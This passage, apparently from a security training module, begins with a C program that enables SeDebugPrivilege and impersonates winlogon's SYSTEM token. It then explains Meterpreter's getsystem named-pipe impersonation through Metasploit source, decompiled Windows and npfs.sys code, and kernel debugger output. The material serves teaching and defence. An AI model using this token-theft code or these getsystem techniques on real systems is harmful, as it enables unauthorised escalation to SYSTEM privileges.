    NtQuerySystemInformation(SystemHandleInformation, handleTableInformation, SystemHandleInformationSize, &returnLenght);
    for (ULONG i = 0; i < handleTableInformation->NumberOfHandles; i++)
    {
        SYSTEM_HANDLE_TABLE_ENTRY_INFO handleInfo = handleTableInformation->Handles[i];
        if (handleInfo.UniqueProcessId == ProcessId && handleInfo.HandleValue == hObject)
        {
            wprintf(L"[+] Access Token handle 0x%x at 0x%p\n", handleInfo.HandleValue, handleInfo.Object);
            return handleInfo.Object;
        }
    }
    return 0;
}

BOOL SetPrivilege(LPCWSTR lpszPrivilege)
{
    TOKEN_PRIVILEGES tp = { 0 };
    HANDLE hCurrentProcessToken;
    LUID luid;

    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &hCurrentProcessToken))
    {
        wprintf(L"OpenProcessToken error: %u\n", GetLastError());
        return FALSE;
    }

    if (!LookupPrivilegeValue(NULL, lpszPrivilege, &luid))
    {
        wprintf(L"LookupPrivilegeValue error: %u\n", GetLastError());
        return FALSE;
    }
    tp.PrivilegeCount = 1;
    tp.Privileges[0].Luid = luid;
    tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;

    if (!AdjustTokenPrivileges(hCurrentProcessToken, FALSE, &tp, sizeof(TOKEN_PRIVILEGES), NULL, NULL))
    {
        wprintf(L"AdjustTokenPrivileges error: %u\n", GetLastError());
        return FALSE;
    }
    if (GetLastError() == ERROR_NOT_ALL_ASSIGNED)
    {
        wprintf(L"The token does not have the specified privilege. \n");
        return FALSE;
    }
    return TRUE;
}

DWORD FindProcess(LPCWSTR procname) {

    HANDLE hProcSnap;
    PROCESSENTRY32W pe32;
    DWORD pid = 0;

    hProcSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (INVALID_HANDLE_VALUE == hProcSnap) return 0;

    pe32.dwSize = sizeof(PROCESSENTRY32W);

    if (!Process32FirstW(hProcSnap, &pe32)) {
        CloseHandle(hProcSnap);
        return 0;
    }

    while (Process32NextW(hProcSnap, &pe32)) {
        if (lstrcmpiW(procname, pe32.szExeFile) == 0) {
            pid = pe32.th32ProcessID;
            break;
        }
    }

    CloseHandle(hProcSnap);

    return pid;
}

VOID PrintUsername() {
    WCHAR Username[256];
    DWORD UsernameSize = 256;
    GetUserNameW(Username, &UsernameSize);
    wprintf(L"[+] User:%s\n", Username);
}

VOID EnumRegistry(LPCWSTR key) {
    HKEY hKey;
    DWORD NumSubKeys;
    LSTATUS hr;
    if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, key, 0, KEY_ALL_ACCESS, &hKey) == ERROR_SUCCESS)
        wprintf(L"[+] Enumerate %s key using RegOpenKeyEx!\n", key);
    if (RegQueryInfoKeyW(hKey, NULL, NULL, NULL, &NumSubKeys, NULL, NULL, NULL, NULL, NULL, NULL, NULL) == ERROR_SUCCESS) {
        if (NumSubKeys) {
            for (DWORD i = 0; i < NumSubKeys; i++) {
                WCHAR SubkeyName[256];
                DWORD SubkeyNameLen = 256;
                hr = RegEnumKeyExW(hKey, i, SubkeyName, &SubkeyNameLen, NULL, NULL, NULL, NULL);
                if (hr == ERROR_SUCCESS) {
                    wprintf(L"|_ %s\\%s\n", key, SubkeyName);
                }
            }
        }
    }
    else {
        wprintf(L"[-] Error opening key.\n");
    }
}

int main() {
    HANDLE hProcess;
    HANDLE hToken;
    HANDLE hThreadToken;

    PrintUsername();
    EnumRegistry(L"SECURITY");

    if (SetPrivilege(L"SeDebugPrivilege")) {
        wprintf(L"[+] SeDebugPrivilege enabled!\n");
    }

    DWORD winlogon_pid = FindProcess(L"winlogon.exe");

    hProcess = OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, winlogon_pid);
    if (hProcess) {
        wprintf(L"[+] OpenProcess!\n");
    }
    else {
        wprintf(L"[-] Failed to OpenProcess:%d\n", GetLastError());
    }
    if (OpenProcessToken(hProcess, TOKEN_QUERY | TOKEN_DUPLICATE, &hToken)) {
        wprintf(L"[+] OpenProcessToken!\n");
        GetHandleAddress(GetCurrentProcessId(), (USHORT)(ULONG_PTR)hToken);
    }
    else {
        wprintf(L"[-] Failed to OpenProcessToken:%d\n", GetLastError());
    }
    ImpersonateLoggedOnUser(hToken);

    if (GetLastError() == ERROR_SUCCESS) {
        wprintf(L"[+] ImpersonateLoggedOnUser!\n");
    }
    else {
        wprintf(L"[-] Failed to ImpersonateLoggedOnUser:%d\n", GetLastError());
    }
    OpenThreadToken(GetCurrentThread(), TOKEN_QUERY, TRUE, &hThreadToken);
    if (hThreadToken) {
        wprintf(L"[+] OpenThreadToken!\n");
        GetHandleAddress(GetCurrentProcessId(), (USHORT)(ULONG_PTR)hThreadToken);
    }
    else {
        wprintf(L"[-] Failed to OpenThreadToken:%d\n", GetLastError());
    }

    system("pause");
    PrintUsername();
    EnumRegistry(L"SECURITY");
}
```


# Meterpreter GetSystem
---

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">Scroll to the bottom of some of the previous sections and click "<code>Click here to spawn the target system!</code>". 
        Then connect to the Target IP via RDP using the provided credentials. 
        Most actions and commands described from this point until the end of the section can be executed directly on the target system, allowing a more complete understanding of the presented concepts.</p>
    </div>
</div>

<u>Within the test VM, we can locate the capture and supporting files at the following paths:</u>

- **kernel32.dll.i64**: `C:\Users\Administrator\Desktop\DLLs\kernel32.dll.i64`
- **npfs.sys.i64**: `C:\Users\Administrator\Desktop\DLLs\npfs.sys.i64`

---

The Meterpreter [getsystem](https://docs.rapid7.com/metasploit/meterpreter-getsystem/) technique is a post-exploitation feature in Metasploit that attempts to elevate the current Meterpreter session’s privileges to the highest level on a Windows system. When we run `getsystem`, Meterpreter tries several local privilege escalation methods (such as exploiting token impersonation, named pipe services, or specific system misconfigurations) to swap or impersonate a more powerful security context than the one we initially compromised. The three techniques that can be used by `getsystem` are as follows:

| Technique Name                     | Type / Description                                                                                               | How It Works (Summary)                                                                                                                     |
|------------------------------------|------------------------------------------------------------------------------------------------------------------|--------------------------------------------------------------------------------------------------------------------------------------------|
| ELEVATE_TECHNIQUE_SERVICE_NAMEDPIPE  | Named Pipe Impersonation (In Memory / Admin)                                                                     | Creates a named pipe and a service that runs `cmd.exe` as `SYSTEM`. `cmd.exe` connects to the pipe, Meterpreter impersonates that client, and if successful the session is elevated to `NT AUTHORITY\SYSTEM` without writing files to disk. |
| ELEVATE_TECHNIQUE_SERVICE_NAMEDPIPE2 | Named Pipe Impersonation (Dropper / Admin)                                                                       | Drops a DLL to disk and creates a service that runs `rundll32.exe` as `SYSTEM`. The DLL, executed as `SYSTEM`, connects back to Meterpreter via a named pipe, allowing Meterpreter to impersonate `SYSTEM` and elevate the session.       |
| ELEVATE_TECHNIQUE_SERVICE_TOKENDUP   | Token Duplication (In Memory / Admin)                                                                            | Requires `SeDebugPrivilege`. Meterpreter finds a target service process running as `SYSTEM`, injects `elevator.dll` reflectively into it, duplicates the `SYSTEM` access token from that process, and applies it to the Meterpreter session.|

---
## ELEVATE_TECHNIQUE_SERVICE_NAMEDPIPE

In Meterpreter, [Named Pipe Impersonation (In Memory/Admin)](https://docs.rapid7.com/metasploit/meterpreter-getsystem/#elevate_technique_service_namedpipe) is performed by the [elevate_via_service_namedpipe](https://github.com/rapid7/metasploit-payloads/blob/master/c/meterpreter/source/extensions/priv/namedpipe.c#L142) function.

```shell
meterpreter > getuid
Server username: DESKTOP-ALFBT6F\Kevin

meterpreter > getsystem
...got system via technique 1 (Named Pipe Impersonation (In Memory/Admin)).

meterpreter > getuid
Server username: NT AUTHORITY\SYSTEM
```

The `elevate_via_service_namedpipe` function first checks the OS version and generates a service name by using [met_api->packet.get_tlv_value_string(packet, TLV_TYPE_ELEVATE_SERVICE_NAME)](https://github.com/rapid7/metasploit-payloads/blob/master/c/meterpreter/source/extensions/priv/namedpipe.c#L166). It then constructs the CMD command `cmd.exe /c echo "service name" > \\.\pipe\"service name\"`, using `echo` to send the service name to the named pipe. The `elevate_namedpipe_thread` function is executed through `met_api->thread.create` with the service pipe name and appropriate semaphore values.

```cpp
// <SNIP>

if (!GetVersionEx(&os)) {
			BREAK_ON_ERROR("[ELEVATE] elevate_via_service_namedpipe: GetVersionEx failed")
		}

		// filter out Windows NT4
		if (os.dwMajorVersion == 4 && os.dwMinorVersion == 0) {
			SetLastError(ERROR_CALL_NOT_IMPLEMENTED);
			BREAK_ON_ERROR("[ELEVATE] elevate_via_service_namedpipe: Windows NT4 not supported.")
		}

		cpServiceName = met_api->packet.get_tlv_value_string(packet, TLV_TYPE_ELEVATE_SERVICE_NAME);
		if (!cpServiceName) {
			BREAK_WITH_ERROR("[ELEVATE] elevate_via_service_namedpipe. invalid arguments",
				ERROR_BAD_ARGUMENTS);
		}

		_snprintf_s(cServicePipe, sizeof(cServicePipe), MAX_PATH,
			"\\\\.\\pipe\\%s", cpServiceName);

		_snprintf_s(cServiceArgs, sizeof(cServiceArgs), MAX_PATH,
			"cmd.exe /c echo %s > %s", cpServiceName, cServicePipe);

		hSem = CreateSemaphore(NULL, 0, 1, NULL);
		PostImpersonation.pCallback = set_meterp_thread_use_current_token;
		PostImpersonation.pCallbackParam = remote;

		pThread = met_api->thread.create(elevate_namedpipe_thread, &cServicePipe, hSem, &PostImpersonation);
		if (!pThread) {
			BREAK_WITH_ERROR("[ELEVATE] elevate_via_service_namedpipe. met_api->thread.create failed",
				ERROR_INVALID_HANDLE);
		}

// <SNIP>
```

The [elevate_namedpipe_thread](https://github.com/rapid7/metasploit-payloads/blob/7b85649745026c0fa7c9e2c76a720ee9705ec71c/c/meterpreter/source/extensions/priv/namedpipe.c#L42) function creates the named pipe by using the [CreateNamedPipe](https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-createnamedpipea) API.


```cpp
DWORD THREADCALL elevate_namedpipe_thread(THREAD * thread)
{
	DWORD dwResult                               = ERROR_ACCESS_DENIED;
	HANDLE hPipe                                 = NULL;
	HANDLE hSem                                  = NULL;
	char * cpPipeName                            = NULL;
	BYTE bMessage[128]                           = {0};
	DWORD dwBytes                                = 0;
	BOOL bImpersonated                           = FALSE;
	PPRIV_POST_IMPERSONATION pPostImpersonation  = NULL;

	do {
		if (!thread) {
			BREAK_WITH_ERROR("[ELEVATE] elevate_namedpipe_thread. invalid thread", ERROR_BAD_ARGUMENTS);
		}

		cpPipeName         = (char *)thread->parameter1;
		hSem               = (HANDLE)thread->parameter2;
		pPostImpersonation = (PPRIV_POST_IMPERSONATION)thread->parameter3;

		if (!cpPipeName) {
			BREAK_WITH_ERROR("[ELEVATE] elevate_namedpipe_thread.  invalid thread arguments",
				ERROR_BAD_ARGUMENTS);
		}

		dprintf("[ELEVATE] pipethread. CreateNamedPipe(%s)", cpPipeName);

		// create the named pipe for the client service to connect to
		hPipe = CreateNamedPipe(cpPipeName,
			PIPE_ACCESS_DUPLEX, PIPE_TYPE_MESSAGE|PIPE_WAIT, 1, 0, 0, 0, NULL);

		if (!hPipe) {
			BREAK_ON_ERROR("[ELEVATE] elevate_namedpipe_thread. CreateNamedPipe failed");
		}

    // <SNIP>
```

[CreateNamedPipe](https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-createnamedpipea) in `kernelbase.dll` triggers a call to [NtCreateNamedPipeFile](https://learn.microsoft.com/en-us/windows/win32/devnotes/nt-create-named-pipe-file). On the kernel side, `NtCreateNamedPipeFile` calls `IoCreateFile`, which sends an [IRP_MJ_CREATE_NAMED_PIPE](https://learn.microsoft.com/en-us/previous-versions/windows/drivers/ifs/irp-mj-create-named-pipe) request via `IofCallDriver` to the Named Pipe File System (NPFS) driver (`npfs.sys`). NPFS handles this in `NpFsdCreateNamedPipe`, creating a file object that represents the named pipe:

```cpp
HANDLE __stdcall CreateNamedPipeW(
        LPCWSTR lpName,
        DWORD dwOpenMode,
        DWORD dwPipeMode,
        DWORD nMaxInstances,
        DWORD nOutBufferSize,
        DWORD nInBufferSize,
        DWORD nDefaultTimeOut,
        LPSECURITY_ATTRIBUTES lpSecurityAttributes)
{

// <SNIP>

  v18 = NtCreateNamedPipeFile(
          &NamedPipeFileHandle,
          v16 | dwOpenMode & 0x10C0000,
          &ObjectAttributes,
          &IoStatusBlock,
          ShareAccess,
          ((dwOpenMode & 0x80000) == 0) | 2,
          ((int)dwOpenMode >> 31) & 2 | ~(dwOpenMode >> 25) & 0x20,
          WriteModeMessage,
          (dwPipeMode >> 1) & 1,
          dwPipeMode & 1,
          MaxInstances,
          nInBufferSize,
          nOutBufferSize,
          &DefaultTimeOut);

// <SNIP>
```

An [IRP](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/wdm/ns-wdm-_irp) is the main I/O Manager structure for communication between drivers. It consists of:

* [Header](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/wdm/ns-wdm-_irp#:~:text=Header%2C%20or%20fixed%20part%20of%20the%20packet), which stores the request type, size, target `DeviceObject`, user and system buffers, stack location count, and request state.
* [I/O stack locations](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/wdm/ns-wdm-_io_stack_location), one per driver in the layered stack, containing major and minor function codes, parameters, and pointers to `DeviceObject` and `FileObject`.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">The following steps require remote kernel debugging instead of local debugging, so you are not expected to perform the WinDbg steps shown in this section, which is for informational purposes only.</p>
    </div>
</div>


Using kernel debugging, we can set a breakpoint on `NpFsdCreateNamedPipe` and then continue execution.

```shell
kd> bp NpFsdCreateNamedPipe
kd> bl
 0    e Disable Clear    fffff802`13bbb140    0001 (0001) Npfs!NpFsdCreateNamedPipe
```

When the breakpoint is reached, we use the following WinDbg command to inspect the IRP header for [IRP_MJ_CREATE_NAMED_PIPE](https://learn.microsoft.com/en-us/previous-versions/windows/drivers/ifs/irp-mj-create-named-pipe):

```shell
kd> dx -r1 -nv (*((ntkrnlmp!_IRP *)@rdx))                                 
<...> [Type: _IRP]

   [+0x000] Type                    : 6 [Type: short]
   [+0x002] Size                    : 0x160 [Type: unsigned short]
   [+0x004] AllocationProcessorNumber : 0x1 [Type: unsigned short]
   [+0x006] Reserved                : 0x0 [Type: unsigned short]
   [+0x008] MdlAddress              : 0x0 [Type: _MDL *]
   [+0x010] Flags                   : 0x884 [Type: unsigned long]
   [+0x018] AssociatedIrp           : [Type: <anonymous‑tag>]
   [+0x020] ThreadListEntry         : [Type: LIST_ENTRY]
   [+0x030] IoStatus                : [Type: _IO_STATUS_BLOCK]
   [+0x038] RequestorMode           : 1 [Type: char]
   [+0x039] PendingReturned         : 0x0 [Type: unsigned char]
   [+0x03a] StackCount              : 2 [Type: char]
   [+0x03b] CurrentLocation         : 1 [Type: char]
   [+0x03c] Cancel                  : 0x0 [Type: unsigned char]
   [+0x03d] CancelIrql              : 0x0 [Type: unsigned char]
   [+0x03e] ApcEnvironment          : 0 [Type: char]
   [+0x03f] AllocationFlags         : 0x4 [Type: unsigned char]
   [+0x040] UserIosb                : 0xffff81926c3510 [Type: _IO_STATUS_BLOCK *]
   [+0x048] UserEvent               : 0x0 [Type: _KEVENT *]
   [+0x050] Overlay                 : [Type: <anonymous‑tag>]
   [+0x060] CancelRoutine           : 0x0 [Type: void (__cdecl *)(_DEVICE_OBJECT *, _IRP *)]
   [+0x068] UserBuffer              : 0x0 [Type: void *]
   [+0x078] Tail                    : [Type: <anonymous‑tag>]
```

The IRP contains a pointer to the current stack location inside the `Overlay` structure in the `Tail` union:

```c
typedef struct _IRP {
  __volatile PDRIVER_CANCEL CancelRoutine;
  PVOID                     UserBuffer;
  union {
    struct {
      union {
        KDEVICE_QUEUE_ENTRY DeviceQueueEntry;
        struct { PVOID DriverContext[4]; };
      };
      PETHREAD Thread;
      PCHAR AuxiliaryBuffer;
      struct {
        LIST_ENTRY ListEntry;
        union {
          struct _IO_STACK_LOCATION *CurrentStackLocation;
          ULONG                     PacketType;
        };
      };
      PFILE_OBJECT OriginalFileObject;
    } Overlay;
    KAPC  Apc;
    PVOID CompletionKey;
  } Tail;
} IRP;
```

`CurrentStackLocation` is located at offset `_IRP+0xb8`, determined by adding the `Tail` offset `0x78`, the `Overlay` offset `0x0`, and the `CurrentStackLocation` offset `0x40`:

```shell
dx -r1 -nv (*((ntkrnlmp!_IRP *)@rdx)).Tail 
dx -r1 -nv (*((ntkrnlmp!_IRP *)@rdx)).Tail.Overlay 
```

The [IO_STACK_LOCATION](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/wdm/ns-wdm-_io_stack_location) structure is used for `CurrentStackLocation`. The `MajorFunction` value `0x1` corresponds to `IRP_MJ_CREATE_NAMED_PIPE`.

```shell
kd> dx -r1 -nv (*((ntkrnlmp!_IO_STACK_LOCATION *)(*((ntkrnlmp!_IRP *)@rdx)).Tail.Overlay.CurrentStackLocation))
   [+0x000] MajorFunction    : 0x1 [Type: unsigned char]
   [+0x001] MinorFunction    : 0x0 [Type: unsigned char]
   [+0x002] Flags            : 0x0 [Type: unsigned char]
   [+0x003] Control          : 0xe0 [Type: unsigned char]
   [+0x008] Parameters       : [Type: <anonymous‑tag>]
   [+0x028] DeviceObject     : 0xffffb508fe95410 : Device for "\FileSystem\Npfs" [Type: _DEVICE_OBJECT *]
   [+0x030] FileObject       : 0xffffb508fe3d5ec0 [Type: _FILE_OBJECT *]
   [+0x038] CompletionRoutine: 0xfffff8020b91bf90 [Type: long (__cdecl*)( _DEVICE_OBJECT *, _IRP *, void *)]
   [+0x040] Context          : 0xffffb508f37e7660 [Type: void *]
```

The `FileObject` field points to a `FILE_OBJECT` representing the open file. `FILE_OBJECT` uses `FsContext` to reference the File Control Block (FCB), which represents unique file objects including files, directories, and named pipes.

```shell
kd> dx -r1 ((ntkrnlmp!_FILE_OBJECT *)0xfffb508f36d5cf0)
ntkrnlmp!_FILE_OBJECT *0xfffb508f36d5cf0 : 0xfffb508f

   [+0x000] Type                 : 5 [Type: short]
   [+0x002] Size                 : 216 [Type: short]
   [+0x008] DeviceObject         : 0xfffb508ef985410 : Device for "\FileSystem\Npfs"
   [+0x010] Vpb                  : 0x0 [Type: _VPB *]
   [+0x018] FsContext            : 0x0 [Type: void *]
   [+0x020] FsContext2           : 0x0 [Type: void *]
   [+0x028] SectionObjectPointer : 0x0 [Type: _SECTION_OBJECT_POINTERS *]
   [+0x030] PrivateCacheMap      : 0x0 [Type: void *]
   [+0x038] FinalStatus          : 0 [Type: long]
   [+0x040] RelatedFileObject    : 0x0 [Type: _FILE_OBJECT *]
   [+0x048] LockOperation        : 0x0 [Type: unsigned char]
   [+0x049] DeletePending        : 0x0 [Type: unsigned char]
   [+0x04a] ReadAccess           : 0x0 [Type: unsigned char]
   [+0x04b] WriteAccess          : 0x0 [Type: unsigned char]
   [+0x04c] DeleteAccess         : 0x0 [Type: unsigned char]
   [+0x04d] SharedRead           : 0x0 [Type: unsigned char]
   [+0x04e] SharedWrite          : 0x0 [Type: unsigned char]
   [+0x04f] SharedDelete         : 0x0 [Type: unsigned char]
   [+0x050] Flags                : 0x2 [Type: unsigned long]
   [+0x058] FileName             : "\Impersonation" [Type: _UNICODE_STRING]
   [+0x068] CurrentByteOffset    : {0} [Type: _LARGE_INTEGER]
   [+0x070] Waiters              : 0x0 [Type: unsigned long]
   [+0x074] Busy                 : 0x0 [Type: unsigned long]
   [+0x078] LastLock             : 0x0 [Type: void *]
   [+0x080] Lock                 : [Type: _KEVENT]
   [+0x098] Event                : [Type: _KEVENT]
   [+0x0b0] CompletionContext    : 0x0 [Type: _IO_COMPLETION_CONTEXT *]
   [+0x0b8] IrpListLock          : 0x0 [Type: unsigned __int64]
   [+0x0c0] IrpList              : [Type: _LIST_ENTRY]
   [+0x0d0] FileObjectExtension  : 0x0 [Type: void *]
```

<!-- 
![image](images/module-334-053.png)<br> -->

`FILE_OBJECT` uses `FsContext2` to reference a Context Control Block (CCB). When NPFS receives an `IRP_MJ_CREATE_NAMED_PIPE` for a new pipe, it creates FCB and CCB, initializing the FCB for the pipe. If the pipe exists, NPFS allocates a new CCB and adds it to the FCB’s CCB list. The CCB uses two data queues for read/write operations. CCB structure is defined by [NP_CCB](https://doxygen.reactos.org/d4/d94/struct__NP__CCB.html):

```c
typedef struct _NP_CCB
{
    NODE_TYPE_CODE NodeType;
    UCHAR NamedPipeState;
    UCHAR ReadMode[2];
    UCHAR CompletionMode[2];
    SECURITY_QUALITY_OF_SERVICE ClientQos;
    LIST_ENTRY CcbEntry;
    PNP_FCB Fcb;
    PFILE_OBJECT FileObject[2];
    PEPROCESS Process;
    PVOID ClientSession;
    PNP_NONPAGED_CCB NonPagedCcb;
    NP_DATA_QUEUE DataQueue[2];
    PSECURITY_CLIENT_CONTEXT ClientContext;
    LIST_ENTRY IrpList;

} NP_CCB, *PNP_CCB;
```

The CCB holds a pointer to a `ClientContext` of type [SECURITY_CLIENT_CONTEXT](https://www.nirsoft.net/kernel_struct/vista/SECURITY_CLIENT_CONTEXT.html), used for client impersonation:

```shell
nt!_SECURITY_CLIENT_CONTEXT
   +0x000 SecurityQos             : _SECURITY_QUALITY_OF_SERVICE
   +0x010 ClientToken             : Ptr64 Void
   +0x018 DirectAccessClientToken : UChar
   +0x019 DirectAccessEffectiveOnly : UChar
   +0x01a ServerIsRemote          : UChar
   +0x01c ClientTokenControl      : _TOKEN_CONTROL
```



When writing data to the pipe, NPFS (`npfs.sys`) calls `NpFsdWrite`, which invokes `NpCommonWrite`. `NpCommonWrite` then calls `NpWriteDataQueue` to enqueue the data. `NpWriteDataQueue` allocates a `DATA_ENTRY` and, if dynamic impersonation is enabled, creates a client security context by using [SeCreateClientSecurity](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/ntifs/nf-ntifs-secreateclientsecurity) with the client thread and the CCB `ClientSecurityQos` at offset `0xC`. The resulting pointer is stored in the CCB at offset `0x108`. The function also handles referencing and dereferencing the client token by using [SeTokenType](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/ntifs/nf-ntifs-setokentype), [PsDereferencePrimaryToken](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/ntifs/nf-ntifs-psdereferenceprimarytoken), or `PsDereferenceImpersonationToken` as appropriate.


```cpp
__int64 __fastcall NpWriteDataQueue(
        __int64 **a1,
        int a2,
        __int64 a3,
        __int64 a4,
        int a5,
        unsigned int *a6,
        __int64 a7,
        int a8,
        __int64 a9,
        __int64 a10)
{
  // <SNIP>

  pClientContext = ExAllocatePoolWithQuotaTag(9, 0x48, 'sFpN');
  v25 = pClientContext;
  if ( pClientContext )
  {
    ClientSecurity = SeCreateClientSecurity(ClientThread, CCB + 0xC, 0, pClientContext);
    if ( ClientSecurity >= 0 )
    {
LABEL_28:
      if ( ClientSecurity < 0 )
        goto LABEL_90;
      if ( v25 )
      {
        CCP_PSECURITY_CLIENT_CONTEXT = CCB;
        v28 = *(_QWORD *)(CCB + 0x108);
        v29 = v28;
        if ( v28 && v28 != -1 )
        {
          v30 = SeTokenType(*(_QWORD *)(v28 + 0x10));
          v31 = *(_QWORD *)(v28 + 0x10);
          if ( v30 == 1 )
            PsDereferencePrimaryToken(v31);
          else
            PsDereferenceImpersonationToken(v31);
          ExFreePoolWithTag(v28, 0);
          CCP_PSECURITY_CLIENT_CONTEXT = CCB;
          v29 = *(_QWORD *)(CCB + 0x108);
        }

  // <SNIP>
```



An initialized pipe with FCB and CCB shows `FsContext2` (CCB) at `0xffff9e85d10064d3`. NPFS applies a logical OR 3 to the CCB address before storing it in `FsContext2`, yielding `0xffff9e85d10064d0`.

```shell
kd> dx -r1 ((ntkrnlmp!_FILE_OBJECT *)0xffffb508f33c1a40)
ntkrnlmp!_FILE_OBJECT *0xffffb508f33c1a40 : 0xffffb508f33c1a40

   [+0x000] Type                 : 5 [Type: short]
   [+0x002] Size                 : 216 [Type: short]
   [+0x008] DeviceObject         : 0xffffb508ef985410 : Device for "\FileSystem\Npfs"
   [+0x010] Vpb                  : 0x0 [Type: _VPB *]
   [+0x018] FsContext            : 0xffff9e85d04ab7e0 [Type: void *]
   [+0x020] FsContext2           : 0xffff9e85d10064d3 [Type: void *]  <-----
   [+0x028] SectionObjectPointer : 0x0 [Type: _SECTION_OBJECT_POINTERS *]
   [+0x030] PrivateCacheMap      : 0x1 [Type: void *]
   [+0x038] FinalStatus          : 0 [Type: long]
   [+0x040] RelatedFileObject    : 0x0 [Type: _FILE_OBJECT *]
   [+0x048] LockOperation        : 0x0 [Type: unsigned char]
   [+0x049] DeletePending        : 0x0 [Type: unsigned char]
   [+0x04a] ReadAccess           : 0x0 [Type: unsigned char]
   [+0x04b] WriteAccess          : 0x0 [Type: unsigned char]
   [+0x04c] DeleteAccess         : 0x0 [Type: unsigned char]
   [+0x04d] SharedRead           : 0x0 [Type: unsigned char]
   [+0x04e] SharedWrite          : 0x0 [Type: unsigned char]
   [+0x04f] SharedDelete         : 0x0 [Type: unsigned char]
   [+0x050] Flags                : 0x40082 [Type: unsigned long]
   [+0x058] FileName             : "\Impersonation" [Type: _UNICODE_STRING]
   [+0x068] CurrentByteOffset    : {0} [Type: _LARGE_INTEGER]
```

![WinDbg dx output dumping an ntkrnlmp!_FILE_OBJECT structure; highlighted fields include DeviceObject for \FileSystem\Npfs and FileName set to “Impersonation”.](images/module-334-055.png)<br>

The CCB memory layout after a write updates `NamedPipeState` to Connected, sets read and completion modes for the client and server, configures client QoS, adds client file object reference, and initializes the Data Queue and Client Security Context at `0xffff9e85d09bda20`.

![Hex/memory viewer showing the virtual address 0xffff9e85d10064d0 in byte format, with a block of bytes highlighted (top row and one later row).](images/module-334-054.png)<br>

Applying [SECURITY_CLIENT_CONTEXT](https://www.nirsoft.net/kernel_struct/vista/SECURITY_CLIENT_CONTEXT.html) to `0xffff9e85d09bda20` allows the extraction of the client token from `ClientToken`.

```shell
kd> dt _SECURITY_CLIENT_CONTEXT 0xffff9e85d09bda20
nt!_SECURITY_CLIENT_CONTEXT
   +0x000 SecurityQos             : _SECURITY_QUALITY_OF_SERVICE
   +0x010 ClientToken             : 0xffff9e85cf4e56b0 Void
   +0x018 DirectAccessClientToken : 0x1 ''
   +0x019 DirectAccessEffectiveOnly : 0x1 ''
   +0x01a ServerIsRemote          : 0 ' '
   +0x01c ClientTokenControl      : _TOKEN_CONTROL

kd> !token 0xffff9e85cf4e56b0
TOKEN 0xffff9e85cf4e56b0
User: S-1-5-21-334719175-2986896401-893929230-1000
User Groups:
   00 S-1-5-21-334719175-2986896401-893929230-513
       Attributes - Mandatory Default Enabled
   01 S-1-1-0
       Attributes - Mandatory Default Enabled
   02 S-1-5-114
       Attributes - Mandatory Default Enabled
   03 S-1-5-32-544
```

In Meterpreter, [elevate_namedpipe_thread](https://github.com/rapid7/metasploit-payloads/blob/8125bd425327514455904cf08a16da1115403f20/c/meterpreter/source/extensions/priv/namedpipe.c#L42) waits for the client connection and calls [ImpersonateNamedPipeClient](https://learn.microsoft.com/en-us/windows/win32/api/namedpipeapi/nf-namedpipeapi-impersonatenamedpipeclient) to impersonate it. `ImpersonateNamedPipeClient` is implemented in `kernelbase.dll`.

```c
// <SNIP>
            if (hSem) {
                if (!ReleaseSemaphore(hSem, 1, NULL)) {
					BREAK_WITH_ERROR("[ELEVATE] elevate_namedpipe_thread. ReleaseSemaphore failed",
						ERROR_DBG_TERMINATE_THREAD);
				}
			}

			if (!ConnectNamedPipe(hPipe, NULL)) {
				if (GetLastError() != ERROR_PIPE_CONNECTED)
					continue;
			}

			dprintf("[ELEVATE] elevate_namedpipe_thread. received a client connection");

			if (!ReadFile(hPipe, &bMessage, 1, &dwBytes, NULL)) {
				DisconnectNamedPipe(hPipe);
				CONTINUE_ON_ERROR("[ELEVATE] pipethread. ReadFile failed");
			}

			bImpersonated = ImpersonateNamedPipeClient(hPipe);
			DisconnectNamedPipe(hPipe);
			if (!bImpersonated) {
				CONTINUE_ON_ERROR("[ELEVATE] elevate_namedpipe_thread. ImpersonateNamedPipeClient failed");
			}

// <SNIP>
```

Under the hood, `ImpersonateNamedPipeClient` (`kernelbase.dll`) calls [NtFsControlFile](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/ntifs/nf-ntifs-ntfscontrolfile) to send the `FSCTL_PIPE_IMPERSONATE` control code to NPFS.

```cpp
BOOL __stdcall ImpersonateNamedPipeClient(HANDLE hNamedPipe)
{
  NTSTATUS v2; // eax
  NTSTATUS Status; // ebx
  __int64 v5; // rcx
  struct _IO_STATUS_BLOCK IoStatusBlock; // [rsp+50h] [rbp+17h] BYREF
  struct _OBJECT_ATTRIBUTES ObjectAttributes; // [rsp+60h] [rbp+27h] BYREF
  void *EventHandle; // [rsp+A8h] [rbp+6Fh] BYREF

  memset(&ObjectAttributes.RootDirectory, 0, 20);
  ObjectAttributes.Length = 48;
  *(_OWORD *)&ObjectAttributes.SecurityDescriptor = 0;
  v2 = NtCreateEvent(&EventHandle, 0x1F0003u, &ObjectAttributes, NotificationEvent, 0);
  if ( v2 < 0 )
  {
    v5 = (unsigned int)v2;
  }
  else
  {
    Status = NtFsControlFile(hNamedPipe, EventHandle, 0, 0, &IoStatusBlock, 0x11001Cu, 0, 0, 0, 0);
    if ( Status == 259 )
    {
      Status = NtWaitForSingleObject(EventHandle, 0, 0);
      if ( Status >= 0 )
        Status = IoStatusBlock.Status;
    }
    NtClose(EventHandle);
    if ( Status >= 0 )
      return 1;
    v5 = (unsigned int)Status;
  }
  BaseSetLastNTError(v5);
  return 0;
}
```



NPFS handles the control code in `NpCommonFileSystemControl`, calculates the Client Security Context from the stack location, `FileObject`, and CCB, and then impersonates the client via `SeImpersonateClientEx` to create a thread token.

```cpp
__int64 __fastcall NpCommonFileSystemControl(__int64 a1, unsigned __int64 a2)
{

  // <SNIP>

